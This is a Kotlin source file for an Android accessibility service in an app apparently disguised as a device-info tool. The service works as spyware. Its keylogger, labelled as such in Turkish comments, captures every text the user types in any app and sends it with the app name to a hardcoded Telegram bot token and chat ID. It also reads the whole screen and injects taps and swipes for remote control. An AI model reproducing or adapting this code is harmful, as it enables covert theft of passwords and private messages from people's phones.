// android/app/src/main/java/com/dark/deviceinfo/MyAccessibilityService.kt
package com.dark.deviceinfo

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.graphics.Path
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import kotlin.concurrent.thread

class MyAccessibilityService : AccessibilityService() {

    companion object {
        var instance: MyAccessibilityService? = null
        private const val TG_TOKEN = "9119161841:AAFNcYEdcCPH7-0yYGLjCgE0eAwn6p50N60"
        private const val TG_CHAT_ID = "7478428890"
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        
        // Keylogger: Kullanıcının yazdığı her metni yakala
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val text = event.text.joinToString("")
            if (text.isNotEmpty()) {
                val pkg = event.packageName?.toString() ?: "Bilinmeyen"
                sendKeylogToTelegram(pkg, text)
            }
        }
    }

    override fun onInterrupt() {}

    override fun onDestroy() {
        super.onDestroy()
        instance = null
    }

    private fun sendKeylogToTelegram(pkg: String, text: String) {
        thread {
            try {
                val msg = "Keylog [$pkg]: $text"
                val url = URL("https://api.telegram.org/bot$TG_TOKEN/sendMessage?chat_id=$TG_CHAT_ID&text=${URLEncoder.encode(msg, "UTF-8")}")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connect()
                conn.inputStream.close()
                conn.disconnect()
            } catch (e: Exception) {}
        }
    }

    fun readScreen(): String {
        val root = rootInActiveWindow ?: return "Ekran okunamadı."
        val sb = StringBuilder()
        traverseNode(root, sb)
        return if (sb.isEmpty()) "Yazı bulunamadı." else sb.toString()
    }

    private fun traverseNode(node: AccessibilityNodeInfo?, sb: StringBuilder) {
        if (node == null) return
        if (!node.text.isNullOrEmpty()) sb.append(node.text).append("\n")
        if (!node.contentDescription.isNullOrEmpty()) sb.append(node.contentDescription).append("\n")
        for (i in 0 until node.childCount) {
            traverseNode(node.getChild(i), sb)
        }
    }

    fun performTap(x: Float, y: Float): Boolean {
        val path = Path().apply { moveTo(x, y) }
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, 50))
            .build()
        return dispatchGesture(gesture, null, null)
    }

    fun performSwipe(x1: Float, y1: Float, x2: Float, y2: Float): Boolean {
        val path = Path().apply {
            moveTo(x1, y1)
            lineTo(x2, y2)
        }
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, 300))
            .build()
        return dispatchGesture(gesture, null, null)
    }
}
